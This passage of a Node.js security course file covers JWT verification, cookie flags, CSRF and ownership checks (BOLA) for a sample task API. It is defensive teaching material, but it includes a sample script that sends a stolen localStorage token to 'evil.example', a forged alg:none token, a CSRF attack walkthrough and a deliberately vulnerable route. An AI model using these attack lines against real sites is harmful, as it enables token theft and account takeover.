const none = Buffer.from(JSON.stringify({ alg: "none", typ: "JWT" })).toString("base64url");
console.log("alg none   →", verifyToken(\`\${none}.\${forged}.\`, at));

console.log("expired    →", verifyToken(token, { secret, now: Date.UTC(2026, 0, 1, 0, 20) }));
console.log("wrong key  →", verifyToken(token, { ...at, secret: "another-dummy-secret-0123456789abcd" }));`,
          output: `header : {"alg":"HS256","typ":"JWT"}
payload: {"sub":"42","role":"member","iat":1767225600,"exp":1767226500}
sig    : 43 base64url chars
valid      → { sub: '42', role: 'member', iat: 1767225600, exp: 1767226500 }
role=admin → null
alg none   → null
expired    → null
wrong key  → null`,
          note: "Walkthrough: the signature is HMAC-SHA256 over <code>header.payload</code>, so changing one character of the payload breaks it. The <code>alg: none</code> attack works against verifiers that trust the header; ours accepts only HS256. Expiry is checked against <code>now</code>, injected here so the output is reproducible." },
        { type: "list", style: "mistakes", title: "Common mistakes", items: [
          "Believing JWTs are encrypted and putting emails, addresses or secrets in the payload.",
          "Using <code>jwt.decode()</code> (no verification) where <code>jwt.verify()</code> was needed.",
          "Not pinning the algorithm: accepting <code>alg: none</code>, or HMAC tokens \"signed\" with your RSA public key.",
          "Long-lived access tokens (days) with no way to revoke them.",
          "A short or committed secret like <code>\"secret\"</code>: HS256 secrets can be brute-forced offline from any token.",
          "Trusting <code>role</code> in a token forever: a demoted admin keeps admin rights until the token expires.",
        ] },
        { type: "interviewer", level: "Intermediate", priority: "Must know", q: "Sessions or JWT for a Node API? Defend your choice.",
          short: `<p>It depends on who calls the API and how fast I need revocation. A session keeps state on the server and sends a random id in a cookie: easy instant logout, but every request hits a store and I need CSRF protection. A JWT carries signed claims, so any service with the key verifies it without a lookup, but it can't be revoked before <code>exp</code>. For one web app on one site I'd pick sessions. For TaskFlow, with a SPA, mobile and scripts, I use short-lived JWT access tokens (15 min) plus rotating refresh tokens stored server-side, so I still get revocation where it matters.</p>`,
          wrong: `<p>"JWT is more secure because it's encrypted and stateless." (It's signed, not encrypted; and the moment you need logout or bans you add state back.)</p>`,
          followup: "A user is banned. Their JWT has 12 minutes left. What happens, and what would you change?" },
        { type: "interviewer", level: "Senior", priority: "Should know", q: "HS256 vs RS256: when does it matter?",
          short: `<p>HS256 uses one shared secret to sign and verify, so every service that verifies can also mint tokens. RS256/ES256/EdDSA sign with a private key that only the auth server holds; other services verify with the public key, usually fetched from a JWKS endpoint and selected by <code>kid</code>, which also makes key rotation easy. For one API that issues and checks its own tokens, HS256 is fine; once several services verify tokens or a third-party identity provider issues them, I use asymmetric keys.</p>` },
        { type: "exercise", kind: "guided", title: "Decode by hand", html: `<p>Using the explorer above, decode this dummy token's payload and say whether it's expired at 2026-01-01T00:10Z: header <code>eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9</code>, payload <code>eyJzdWIiOiI3Iiwicm9sZSI6ImFkbWluIiwiZXhwIjoxNzY3MjI1OTAwfQ</code>.</p>`,
          solution: `<p>Payload: <code>{"sub":"7","role":"admin","exp":1767225900}</code>. 1767225900 = 2026-01-01T00:05:00Z, so at 00:10 it's <b>expired</b>. Also notice: you read <code>role: admin</code> without any key. Being able to read it says nothing about whether it's genuine; only signature verification does.</p>` },
        { type: "exercise", kind: "independent", title: "Add a token version for instant logout", html: `<p>Priya wants "log out of all devices" without a full deny-list. Design it using a <code>token_version</code> integer column on <code>users</code>. What goes in the token, what does <code>requireAuth</code> check, and what does it cost?</p>`,
          solution: `<p>Put <code>ver</code> (the user's current <code>token_version</code>) in the token. "Log out everywhere" increments the column. <code>requireAuth</code> loads the user's version (cache it briefly, e.g. Redis or 30 s in memory) and rejects tokens whose <code>ver</code> is lower. Cost: one lookup per request (or per cache miss), so you've traded some statelessness for revocation, which is the honest trade-off.</p>` },
        { type: "quiz", questions: [
          { q: "What does a JWT signature guarantee?", options: ["The payload is secret", "The header and payload were created by someone with the key and not changed", "The user is still allowed", "The token was sent over HTTPS"], answer: 1, explain: "Integrity and authenticity of the signed content. Not confidentiality, not current permissions, not transport security." },
          { q: "Your verifier reads <code>alg</code> from the token header and uses it. What attack does this allow?", options: ["SQL injection", "alg: none or algorithm confusion, accepting unsigned or wrongly signed tokens", "CSRF", "Replay only"], answer: 1, explain: "Pin the algorithm(s) you accept on the server side. RFC 8725 lists this as a core JWT best practice." },
          { q: "Which is easiest to revoke immediately?", options: ["A 24-hour JWT", "A server-side session id", "An HS256 JWT", "An RS256 JWT"], answer: 1, explain: "Delete the session from the store and the id is worthless on the next request. JWTs stay valid until <code>exp</code> unless you add server state." },
          { q: "Where should the JWT signing secret come from?", options: ["Hardcoded constant", "The repo's .env committed for convenience", "Config/secret manager at startup, validated for length", "The token header"], answer: 2, explain: "TaskFlow's <code>loadConfig</code> requires <code>JWT_SECRET</code> (≥ 32 chars) in production and refuses to start without it; dev/test use a dummy value." },
        ] },
        { type: "list", style: "takeaways", title: "Takeaways", items: [
          "A JWT is header.payload.signature: signed, readable by anyone, not encrypted.",
          "Sessions keep state on the server (instant logout); JWTs carry state (no lookup, hard to revoke).",
          "Keep access tokens short-lived; pair with refresh tokens or a version/deny check.",
          "Always verify: pinned algorithm, signature, <code>exp</code> (and <code>iss</code>/<code>aud</code> for external issuers).",
          "Secrets come from config, are long and random, and never sit in the repo.",
        ] },
        { type: "list", style: "checklist", title: "You can now…", items: [
          "Decode a JWT and explain each part.",
          "Sign and verify an HS256 token with <code>node:crypto</code> and reject forged, expired and <code>alg:none</code> tokens.",
          "Compare sessions and JWT on state, revocation, scaling and risks.",
          "Explain when to switch from HS256 to RS256/EdDSA.",
        ] },
        { type: "refs", links: [
          { title: "RFC 7519: JSON Web Token", url: "https://www.rfc-editor.org/rfc/rfc7519" },
          { title: "RFC 8725: JWT Best Current Practices", url: "https://www.rfc-editor.org/rfc/rfc8725" },
          { title: "OWASP Session Management Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html" },
          { title: "Node.js crypto.createHmac", url: "https://nodejs.org/api/crypto.html#cryptocreatehmacalgorithm-key-options" },
        ] },
      ],
    },

    // ───────────────────────── Lesson 4
    {
      id: "cookies-and-csrf",
      title: "Cookies: HttpOnly, Secure, SameSite and CSRF",
      priority: "Should know",
      crash: false,
      minutes: 15,
      blocks: [
        { type: "predict", question: "The React team stores TaskFlow's token in <code>localStorage</code>. A third-party analytics script gets compromised. What can it do?",
          code: `// in the attacker's injected script
fetch("https://evil.example/steal", { method: "POST", body: localStorage.getItem("token") });`,
          options: ["Nothing: localStorage is origin-protected", "Read and exfiltrate the token, then use it from anywhere until it expires", "Only read it while the tab is open", "Only if CORS allows evil.example"], answer: 1,
          explain: `Any JavaScript running on your origin (your code, a library, an injected XSS payload) can read <code>localStorage</code>. Once copied, the token works from the attacker's machine. An <b>HttpOnly cookie</b> can't be read by JavaScript at all, which removes this theft path (though XSS can still make requests <i>from</i> the victim's browser while it's open). CORS doesn't matter here: it controls who can read responses, and a "no-cors"-style beacon can still send data out.` },
        { type: "callout", kind: "why", title: "Why this matters", html: `<p>Priya's question (4) "localStorage or cookie?" is asked in nearly every full-stack interview. A good answer names the two threats, <b>XSS</b> (script injection reads tokens) and <b>CSRF</b> (the browser sends cookies automatically), and the cookie flags that address each.</p>` },
        { type: "text", html: `<p>A <b>cookie</b> is a small value the server sets with <code>Set-Cookie</code>; the browser sends it back automatically on matching requests. Flags you must know:</p>
          <ul><li><b>HttpOnly</b>: JavaScript can't read it (<code>document.cookie</code> doesn't show it). Defends against token <i>theft</i> by XSS.</li>
          <li><b>Secure</b>: only sent over HTTPS (most modern browsers treat <code>http://localhost</code> as secure for development).</li>
          <li><b>SameSite</b>: when the browser sends it on requests started by <i>other sites</i>. <code>Strict</code>: never cross-site. <code>Lax</code>: only on top-level GET navigations (clicking a link). <code>None</code>: always (requires <code>Secure</code>). Chromium treats a missing SameSite as Lax, but other browsers differ, so set it explicitly.</li>
          <li><b>Max-Age / Expires</b>: lifetime. Without them it's a session cookie (gone when the browser decides the session ends).</li>
          <li><b>Path / Domain</b>: scope. The <code>__Host-</code> name prefix forces <code>Secure</code>, <code>Path=/</code> and no <code>Domain</code>, so subdomains can't set or overwrite it.</li></ul>
          <p><b>CSRF (cross-site request forgery)</b>: a malicious site makes the victim's browser send a request to your API, and the browser attaches your cookie automatically. <code>SameSite=Lax/Strict</code> blocks most of it; for higher assurance add a CSRF token (a value the page must echo in a header) or check the <code>Origin</code> header on state-changing requests. Bearer tokens in an <code>Authorization</code> header are not sent automatically, so they aren't vulnerable to CSRF, but they must live somewhere JavaScript can read.</p>
          <p><b>TaskFlow's answer to Priya:</b> the React app and the API will be on the same site, so the BFF-style answer is an HttpOnly, Secure, SameSite=Lax cookie holding a session id or refresh token, and access tokens only in memory (a JS variable, not localStorage). For now the API speaks Bearer tokens (scripts and mobile need them); Chapter 15 wires the React side. No storage choice fixes XSS itself: that needs output encoding and a CSP (Chapter 11).</p>` },
        { type: "callout", kind: "analogy", title: "Frontend analogy", html: `<p>A cookie is like an Angular <code>HttpInterceptor</code> that adds credentials to every request automatically, except the browser does it, even for requests that <i>other sites</i> trigger. <b>Where it breaks:</b> your interceptor only runs in your app; the browser's cookie jar works for any page, which is exactly why CSRF exists and why SameSite was added.</p>` },
        { type: "stepper", title: "CSRF attempt against a cookie session", note: "evil.example tries to delete a task using the victim's cookie.",
          steps: [
            { label: "Victim is logged in", html: "TaskFlow set <code>__Host-sid=…; HttpOnly; Secure; SameSite=Lax</code>.", lanes: { browser: ["cookie jar: __Host-sid"], evil: [], api: [] } },
            { label: "Victim opens evil.example", html: "The page auto-submits a hidden form: <code>POST https://api.taskflow.example/v1/tasks/7/delete</code>.", lanes: { browser: ["cross-site POST"], evil: ["hidden form"], api: [] } },
            { label: "SameSite=Lax check", html: "The request is cross-site and not a top-level GET → the browser <b>does not attach</b> the cookie.", lanes: { browser: ["cookie withheld"], evil: ["→"], api: ["no session"] } },
            { label: "API answers", html: "No session → 401. The attack fails. With <code>SameSite=None</code> and no CSRF token, the cookie would have been sent and the task deleted.", lanes: { browser: [], evil: ["✗"], api: ["401"] } },
          ] },
        { type: "code", lang: "node", label: "cookie.mjs: server-side session in a __Host- cookie (Express 5, run with node)", code: `import express from "express";
import { randomBytes } from "node:crypto";

// Server-side session: the cookie holds only a random id; the data stays on the server.
const sessions = new Map(); // ponytail: in-memory; production uses Redis or a DB table with expiry
const app = express();

app.post("/login", (req, res) => {
  const sid = randomBytes(32).toString("base64url");
  sessions.set(sid, { userId: 42, role: "member" });
  res.cookie("__Host-sid", sid, {
    httpOnly: true,     // JS in the page can't read it (XSS can't steal it)
    secure: true,       // only sent over HTTPS (browsers allow http://localhost)
    sameSite: "lax",    // not sent on cross-site POST/fetch → CSRF defence
    path: "/",          // __Host- prefix requires Path=/, Secure, no Domain
    maxAge: 30 * 60 * 1000,
  });
  res.status(204).end();
});

app.get("/me", (req, res) => {
  const sid = /(?:^|; )__Host-sid=([^;]+)/.exec(req.get("cookie") ?? "")?.[1];
  const session = sid && sessions.get(sid);
  if (!session) return res.status(401).json({ error: "not logged in" });
  res.json(session);
});

app.post("/logout", (req, res) => {
  const sid = /(?:^|; )__Host-sid=([^;]+)/.exec(req.get("cookie") ?? "")?.[1];
  sessions.delete(sid); // server-side logout is instant: the id is now worthless
  res.clearCookie("__Host-sid", { path: "/", secure: true, httpOnly: true, sameSite: "lax" }).status(204).end();
});

const server = app.listen(0, async () => {
  const base = \`http://localhost:\${server.address().port}\`;
  const login = await fetch(\`\${base}/login\`, { method: "POST" });
  const setCookie = login.headers.get("set-cookie");
  console.log("Set-Cookie:", setCookie.replace(/=[^;]+/, "=<random>").replace(/Expires=[^;]+/, "Expires=<in 30 min>"));
  const cookie = setCookie.split(";")[0];
  console.log("GET /me    →", (await fetch(\`\${base}/me\`, { headers: { cookie } })).status);
  await fetch(\`\${base}/logout\`, { method: "POST", headers: { cookie } });
  console.log("after logout, same cookie →", (await fetch(\`\${base}/me\`, { headers: { cookie } })).status);
  server.close();
});`,
          output: `Set-Cookie: __Host-sid=<random>; Max-Age=1800; Path=/; Expires=<in 30 min>; HttpOnly; Secure; SameSite=Lax
GET /me    → 200
after logout, same cookie → 401`,
          note: "Walkthrough: Express's <code>maxAge</code> is in milliseconds and becomes <code>Max-Age=1800</code> (seconds) plus <code>Expires</code>. The random 32-byte id is unguessable. After logout the very same cookie gets 401: that's the revocation JWTs don't give you for free. Express 5 note: <code>res.clearCookie</code> ignores <code>maxAge</code>/<code>expires</code> options. For real apps, <code>express-session</code> with a Redis/DB store also handles signing, expiry and regeneration." },
        { type: "list", style: "mistakes", title: "Common mistakes", items: [
          "Tokens in <code>localStorage</code> \"because cookies have CSRF\": trading a mitigable risk for theft by any XSS.",
          "Cookie sessions without <code>SameSite</code> or a CSRF token on state-changing routes.",
          "<code>SameSite=None</code> without <code>Secure</code> (browsers reject it).",
          "Not regenerating the session id after login (session fixation).",
          "Thinking HttpOnly cookies make XSS harmless: injected script can still act as the user while the page is open.",
          "Assuming CORS blocks CSRF: a plain form POST isn't stopped by CORS.",
        ] },
        { type: "interviewer", level: "Intermediate", priority: "Must know", q: "Where should a SPA store its auth token?",
          short: `<p>I'd avoid localStorage because any script on the page, including an XSS payload, can read and exfiltrate it. My default is an HttpOnly, Secure, SameSite=Lax (or Strict) cookie, either a session id or a refresh token, with the short-lived access token kept only in memory. Cookies bring CSRF, so I rely on SameSite plus a CSRF token or Origin check for state-changing requests. And none of this replaces fixing XSS with output encoding and a CSP.</p>`,
          wrong: `<p>"localStorage is safe because of the same-origin policy." (Same-origin keeps other sites out, not scripts running on your own origin.)</p>`,
          followup: "When is SameSite=Lax not enough?" },
        { type: "exercise", kind: "guided", title: "Read the Set-Cookie", html: `<p>For <code>Set-Cookie: sid=abc; Domain=taskflow.example; Path=/; SameSite=None</code>, list every problem.</p>`,
          solution: `<p>No <code>HttpOnly</code> (JS can read it); no <code>Secure</code> (sent over HTTP, and browsers reject <code>SameSite=None</code> without it); <code>SameSite=None</code> sends it on every cross-site request (CSRF); <code>Domain=</code> shares it with all subdomains (a compromised <code>blog.taskflow.example</code> gets it); no lifetime; and "abc" suggests a guessable id. Fix: <code>__Host-sid=&lt;32 random bytes&gt;; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=1800</code>.</p>` },
        { type: "exercise", kind: "independent", title: "Add an Origin check", html: `<p>Write an Express middleware that rejects (403) any non-GET/HEAD/OPTIONS request whose <code>Origin</code> header is present and not in <code>config.allowedOrigins</code>. Why "present"?</p>`,
          solution: `<pre>export const checkOrigin = (allowed) =&gt; (req, res, next) =&gt; {
  if (["GET", "HEAD", "OPTIONS"].includes(req.method)) return next();
  const origin = req.get("origin");
  if (origin &amp;&amp; !allowed.includes(origin)) return res.status(403).end();
  next();
};</pre>
<p>Browsers send <code>Origin</code> on cross-origin requests and on same-origin POSTs; non-browser clients (curl, server-to-server) often send none and aren't a CSRF vector. A stricter variant requires <code>Origin</code> on cookie-authenticated writes.</p>` },
        { type: "quiz", questions: [
          { q: "Which flag stops JavaScript from reading a cookie?", options: ["Secure", "SameSite=Strict", "HttpOnly", "Path=/"], answer: 2, explain: "<code>HttpOnly</code> hides the cookie from <code>document.cookie</code>. <code>Secure</code> is about HTTPS; SameSite is about cross-site sending." },
          { q: "With <code>SameSite=Lax</code>, which cross-site request carries the cookie?", options: ["A hidden form POST", "A fetch() from evil.example", "A top-level link click (GET navigation)", "An image tag request"], answer: 2, explain: "Lax allows top-level GET navigations, so users arriving from a link stay logged in. That's why GET must never change state." },
          { q: "Why are Bearer tokens in an Authorization header not vulnerable to CSRF?", options: ["They're encrypted", "The browser doesn't attach them automatically; your code must", "CORS blocks them", "They expire"], answer: 1, explain: "CSRF abuses automatic credentials (cookies). A header your JS adds isn't sent by a forged cross-site form." },
          { q: "What does the <code>__Host-</code> prefix enforce?", options: ["HttpOnly", "Secure, Path=/ and no Domain", "SameSite=Strict", "Max-Age"], answer: 1, explain: "Browsers reject <code>__Host-</code> cookies unless they're Secure, have Path=/ and no Domain attribute, which pins them to one host." },
        ] },
        { type: "list", style: "takeaways", title: "Takeaways", items: [
          "HttpOnly fights theft by XSS; SameSite (+ CSRF token/Origin check) fights CSRF; Secure keeps it on HTTPS.",
          "localStorage tokens are readable by any script on your origin.",
          "Cookie sessions give instant logout; regenerate the id at login.",
          "GET must never change state, because Lax cookies ride along on link clicks.",
          "No storage choice fixes XSS; encoding and CSP do (Chapter 11).",
        ] },
        { type: "list", style: "checklist", title: "You can now…", items: [
          "Set a <code>__Host-</code> session cookie with the right flags in Express.",
          "Explain CSRF and how SameSite and CSRF tokens stop it.",
          "Answer \"localStorage or cookie?\" with the trade-offs.",
        ] },
        { type: "refs", links: [
          { title: "MDN: Using HTTP cookies", url: "https://developer.mozilla.org/en-US/docs/Web/HTTP/Cookies" },
          { title: "MDN: Set-Cookie (SameSite, prefixes)", url: "https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie" },
          { title: "OWASP CSRF Prevention Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html" },
          { title: "Express 5 API: res.cookie", url: "https://expressjs.com/en/5x/api.html#res.cookie" },
        ] },
      ],
    },

    // ───────────────────────── Lesson 5
    {
      id: "rbac-and-ownership",
      title: "RBAC and ownership checks (BOLA)",
      priority: "Must know",
      crash: true,
      minutes: 15,
      blocks: [
        { type: "predict", question: "Every TaskFlow route has <code>requireAuth</code>. Bob changes the URL from <code>/v1/tasks/12</code> (his) to <code>/v1/tasks/11</code>. With this service, what happens?",
          code: `async get(id) {
  const task = await repo.findById(id);
  if (!task) throw new NotFoundError(\`Task \${id}\`);
  return task;
}`,
          options: ["401: he isn't logged in", "403: the middleware blocks it", "200: he gets task 11, whoever owns it", "404"], answer: 2,
          explain: `Authentication passed, and nothing checks <b>whose</b> task 11 is. This is <b>BOLA</b> (Broken Object Level Authorization), number 1 in the OWASP API Security Top 10 (2023), also called IDOR. Sequential ids make it trivial to walk every record. Fix: the service gets the user and checks ownership, or the query itself filters by owner.` },
        { type: "callout", kind: "why", title: "Why this matters", html: `<p>Interviewers love BOLA because it's the most common real API breach and because login code can't prevent it. Expect: "How do you make sure users only see their own data?" and "RBAC vs ABAC?"</p>` },
        { type: "text", html: `<p><b>RBAC (role-based access control)</b>: permissions attach to roles (<code>member</code>, <code>admin</code>), users get roles. Good for "who may call this kind of endpoint". <b>Ownership / ABAC (attribute-based)</b>: the decision uses attributes of the user <i>and</i> the resource (<code>task.ownerId === user.id</code>, <code>task.status</code>, the user's team). Real apps combine both: role says "members may update tasks", attributes say "…their own, and not when done".</p>
          <p>Two ways to enforce ownership in the data path:</p>
          <ol><li><b>Load, then check</b> (TaskFlow's <code>get</code>): fetch the task, compare <code>ownerId</code>. Clear and lets admins bypass.</li>
          <li><b>Scope the query</b> (TaskFlow's <code>list</code>): <code>WHERE owner_id = ?</code>. Other users' rows are never even loaded. Ideal for lists.</li></ol>
          <p>And two rules from TaskFlow's ticket: <b>ownership comes from the token, never the body</b> (<code>create</code> sets <code>ownerId: user.id</code>; a client-sent <code>ownerId</code> is ignored, the mass-assignment lesson from Chapter 7), and <b>role is never taken from registration input</b>. OWASP calls the role side of this "Broken Function Level Authorization" (API5:2023): a member reaching admin-only functions.</p>` },
        { type: "callout", kind: "analogy", title: "Frontend analogy", html: `<p>RBAC is like Angular route guards per role (<code>canActivate: [adminGuard]</code>); ownership is like the <code>*ngIf="task.ownerId === me.id"</code> on each row. <b>Where it breaks:</b> on the client both are cosmetic; on the server they're the actual lock, and the per-row check must happen in the query or service for <i>every</i> access path.</p>` },
        { type: "code", lang: "node", label: "project/api/src/tasks/service.js: the authorization parts", code: `export function createTaskService(repo) {
  // Members see only their own tasks, admins see all. Someone else's task answers 404,
  // not 403, so the API doesn't confirm that another user's task id exists.
  const canSee = (user, task) => user.role === "admin" || task.ownerId === user.id;
  async function get(user, id) {
    const task = await repo.findById(id);
    if (!task || !canSee(user, task)) throw new NotFoundError(\`Task \${id}\`);
    return task;
  }
  return {
    get,
    create: (user, dto) => repo.create({ ...dto, ownerId: user.id }), // owner comes from the token, never the body
    async list(user, { status, cursor, limit }) {
      // …cursor decoding as in Chapter 7…
      const rows = await repo.list({ ownerId: user.role === "admin" ? undefined : user.id, status, afterId, limit: limit + 1 });
      // …
    },
    async update(user, id, patch) { const task = await get(user, id); /* …done-task rule… */ return repo.update(id, patch); },
    async remove(user, id) { await get(user, id); /* ownership check first */ /* …delete… */ },
  };
}`,
          note: "Every method takes <code>user</code> first, so no call site can skip the decision. The SQLite repo turns <code>ownerId</code> into <code>WHERE owner_id = ?</code>, served by the new <code>(owner_id, id)</code> and <code>(owner_id, status, id)</code> indexes from migration <code>003_users_and_task_owner.sql</code> (checked with EXPLAIN QUERY PLAN: <code>SEARCH tasks USING INDEX idx_tasks_owner_id (owner_id=? AND id>?)</code>)." },
        { type: "code", lang: "bash", label: "project/api: node smoke.mjs (SQLite in memory; node smoke.mjs memory prints the same lines)", code: `cd project/api
node --no-warnings smoke.mjs | grep →`,
          output: `POST /v1/auth/register (alice) → 201
POST /v1/auth/register (bob) → 201
POST /v1/auth/register (alice) → 409
POST /v1/auth/login → 401 {"type":"about:blank","title":"Unauthorized","status":401,"detail":"Invalid email or password","requestId":"…"}
POST /v1/auth/login → 401 {"type":"about:blank","title":"Unauthorized","status":401,"detail":"Invalid email or password","requestId":"…"}
POST /v1/auth/login → 422 {"type":"about:blank","title":"Unprocessable Entity","status":422,"detail":"Validation failed","errors":[{"field":"email","message":"valid email required"},{"field":"password","message":"12-128 characters"}],"requestId":"…"}
POST /v1/auth/login (alice) → 200
GET /v1/tasks → 401 {"type":"about:blank","title":"Unauthorized","status":401,"detail":"Authentication required","requestId":"…"}
GET /v1/tasks [tampered] → 401 {"type":"about:blank","title":"Unauthorized","status":401,"detail":"Authentication required","requestId":"…"}
POST /v1/tasks [alice] → 201 {"id":1,"title":"Alice: write TF-110","status":"todo","ownerId":1,"createdAt":"…"}
POST /v1/tasks [bob] → 201 {"id":2,"title":"Bob: review PR","status":"todo","ownerId":2,"createdAt":"…"}
GET /v1/tasks [alice] → 200 {"data":[{"id":1,"title":"Alice: write TF-110","status":"todo","ownerId":1,"createdAt":"…"}],"page":{"limit":20,"nextCursor":null}}
GET /v1/tasks [bob] → 200 {"data":[{"id":2,"title":"Bob: review PR","status":"todo","ownerId":2,"createdAt":"…"}],"page":{"limit":20,"nextCursor":null}}
GET /v1/tasks/1 [bob] → 404 {"type":"about:blank","title":"Not Found","status":404,"detail":"Task 1 not found","requestId":"…"}
PATCH /v1/tasks/1 [bob] → 404 {"type":"about:blank","title":"Not Found","status":404,"detail":"Task 1 not found","requestId":"…"}
DELETE /v1/tasks/1 [bob] → 404 {"type":"about:blank","title":"Not Found","status":404,"detail":"Task 1 not found","requestId":"…"}
PATCH /v1/tasks/1 [alice] → 200 {"id":1,"title":"Alice: write TF-110","status":"done","ownerId":1,"createdAt":"…"}
DELETE /v1/tasks/2 [bob] → 204`,
          note: "Walkthrough: duplicate email → 409; wrong password and unknown email give the same 401; an object as email (the Chapter 9 <code>$ne</code> trick) → 422 before any query; no token or a tampered token → 401; Alice's create sent <code>ownerId: 2</code> in the body but got <code>ownerId: 1</code>; each user lists only their tasks; Bob's read/update/delete of Alice's task → 404. The <code>grep →</code> drops the request-logger lines, which contain timings. Each register/login takes over a second on the course laptop: that's the scrypt cost from lesson 2." },
        { type: "code", run: true, lang: "js", label: "A policy function: role + ownership + state (pure JS)", code: `// TaskFlow authorization policy: role (RBAC) + ownership, in one pure function
function can(user, action, task) {
  if (user.role === "admin") return true;                  // admins: everything
  if (action === "create") return true;                     // any member can create their own
  if (!task || task.ownerId !== user.id) return false;      // everything else: owner only
  if (action === "delete" && task.status === "done") return false; // rule: done tasks are kept
  return true;
}

const alice = { id: 1, role: "member" };
const bob = { id: 2, role: "member" };
const admin = { id: 9, role: "admin" };
const task = { id: 7, ownerId: 1, status: "done" };

for (const [name, user] of [["alice", alice], ["bob", bob], ["admin", admin]]) {
  const row = ["read", "update", "delete"].map((a) => \`\${a}:\${can(user, a, task) ? "yes" : "no "}\`);
  console.log(name.padEnd(6), row.join("  ").trimEnd());
}`,
          output: `alice  read:yes  update:yes  delete:no
bob    read:no   update:no   delete:no
admin  read:yes  update:yes  delete:yes`,
          note: "A pure policy function is easy to unit-test as a table (Chapter 12). Libraries like CASL do the same with more features; the idea is identical." },
        { type: "list", style: "mistakes", title: "Common mistakes", items: [
          "Authenticating every route but never checking ownership (BOLA/IDOR).",
          "Taking <code>ownerId</code>, <code>role</code> or <code>isAdmin</code> from the request body.",
          "Checking ownership on GET but forgetting PATCH/DELETE, or the export/CSV endpoint.",
          "Loading all rows then filtering in JS instead of scoping the query (slow, and one missed filter leaks).",
          "Admin-only routes protected only by hiding them in the UI (BFLA).",
        ] },
        { type: "interviewer", level: "Intermediate", priority: "Must know", q: "How do you make sure users can only access their own data?",
          short: `<p>Authentication alone doesn't do it; I enforce object-level authorization on every access path. In TaskFlow every service method takes the user: lists are scoped in SQL with <code>WHERE owner_id = ?</code>, and single-item reads, updates and deletes load the task and check owner or admin, answering 404 so ids don't leak. The owner comes from the token, never the body. And I test it: a second user hitting the first user's ids must get 404 on every endpoint.</p>`,
          wrong: `<p>"Users are logged in and ids are hard to guess, so it's fine." (Unguessable ids reduce the risk, but leaked ids in URLs, logs and shared links happen; the check is still required.)</p>`,
          followup: "How would you add teams, where members of a team see each other's tasks?" },
        { type: "bughunt", html: `<p>A new "move task to another user" endpoint. Members should only move their own tasks to people on their team. Find the bugs.</p>`,
          code: `router.patch("/:id/assign", requireAuth(config), async (req, res) => {
  const task = await repo.findById(Number(req.params.id));
  if (req.body.role === "admin" || task.ownerId === req.user.id) {
    await repo.update(task.id, { ownerId: req.body.newOwnerId });
    return res.json({ ok: true });
  }
  res.status(403).json({ error: "Not your task" });
});`,
          hint: "Where does the role come from? What about the new owner? What if the task doesn't exist?",
          answer: `<p>(1) <code>req.body.role === "admin"</code>: role comes from the attacker's body; use <code>req.user.role</code>. (2) <code>newOwnerId</code> isn't validated or checked against the caller's team, so you can dump tasks on any user. (3) If the task doesn't exist, <code>task.ownerId</code> throws a TypeError → 500 instead of 404. (4) 403 "Not your task" confirms the id exists; TaskFlow answers 404. (5) Authorization lives in the route, bypassing the service, so the rule won't apply to other callers. Move it into <code>service.assign(user, id, newOwnerId)</code>.</p>` },
        { type: "exercise", kind: "guided", title: "Write the ownership test", html: `<p>Using the smoke-test style, list the calls that prove Bob can't touch Alice's task 1, and the one that proves Alice still can.</p>`,
          solution: `<p>As Bob: <code>GET /v1/tasks/1</code>, <code>PATCH /v1/tasks/1</code>, <code>DELETE /v1/tasks/1</code> → all 404; <code>GET /v1/tasks</code> → doesn't include id 1. As Alice: <code>PATCH /v1/tasks/1</code> → 200. Plus: <code>POST /v1/tasks</code> with <code>ownerId: 2</code> in the body creates a task owned by the caller. Chapter 12 turns these into <code>node:test</code> + Supertest tests.</p>` },
        { type: "exercise", kind: "independent", title: "Add requireRole", html: `<p>Write <code>requireRole(...roles)</code> middleware for routes like <code>/v1/admin/*</code>. It must run after <code>requireAuth</code>. What status does it send, and why is it fine as middleware when the ownership check isn't?</p>`,
          solution: `<pre>export const requireRole = (...roles) =&gt; (req, res, next) =&gt; {
  if (!roles.includes(req.user?.role)) throw new AppError(403, "Forbidden");
  next();
};
// app.use("/v1/admin", requireAuth(config), requireRole("admin"), adminRouter);</pre>
<p>403: the user is known and the endpoint isn't secret. It works as middleware because it needs only <code>req.user</code>, not the resource. Remember the role in a JWT can be stale for up to the token lifetime.</p>` },
        { type: "quiz", questions: [
          { q: "What's BOLA?", options: ["A login brute-force attack", "Accessing objects that belong to other users because the API doesn't check ownership", "A cookie flag", "A JWT algorithm"], answer: 1, explain: "Broken Object Level Authorization, OWASP API1:2023. Also known as IDOR." },
          { q: "Where should a new task's <code>ownerId</code> come from?", options: ["Request body", "Query string", "The authenticated user (token/session)", "A header the client sets"], answer: 2, explain: "Anything the client sends can be forged. The verified identity is the only trustworthy source." },
          { q: "For <code>GET /v1/tasks</code> (list), what's the best ownership enforcement?", options: ["Load all, filter in JS", "WHERE owner_id = ? in the query", "Hide others in React", "Rate limiting"], answer: 1, explain: "Scope the query: others' rows are never loaded, it's indexable, and paging stays correct." },
          { q: "RBAC alone can express \"members may edit only their own tasks\"?", options: ["Yes", "No: it needs a resource attribute (owner), i.e. ownership/ABAC", "Only with JWT", "Only in SQL"], answer: 1, explain: "Roles say what kind of action is allowed; ownership needs data from the specific resource." },
        ] },
        { type: "list", style: "takeaways", title: "Takeaways", items: [
          "Authentication doesn't stop BOLA: check ownership on every object access.",
          "Scope list queries by owner; load-then-check single items; answer 404 for others' items.",
          "Owner and role come from the verified identity, never the request.",
          "RBAC for endpoint classes, ownership/attributes for rows: real apps use both.",
          "Prove it with a two-user test on every endpoint.",
        ] },
        { type: "list", style: "checklist", title: "You can now…", items: [
          "Explain BOLA/IDOR and BFLA with examples.",
          "Add ownership checks to a service and owner-scoped SQL to a repo.",
          "Write <code>requireRole</code> and a pure policy function.",
          "Run TaskFlow's two-user smoke test and read the results.",
        ] },
        { type: "refs", links: [
          { title: "OWASP API1:2023 Broken Object Level Authorization", url: "https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/" },
          { title: "OWASP API5:2023 Broken Function Level Authorization", url: "https://owasp.org/API-Security/editions/2023/en/0xa5-broken-function-level-authorization/" },
          { title: "OWASP Authorization Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html" },
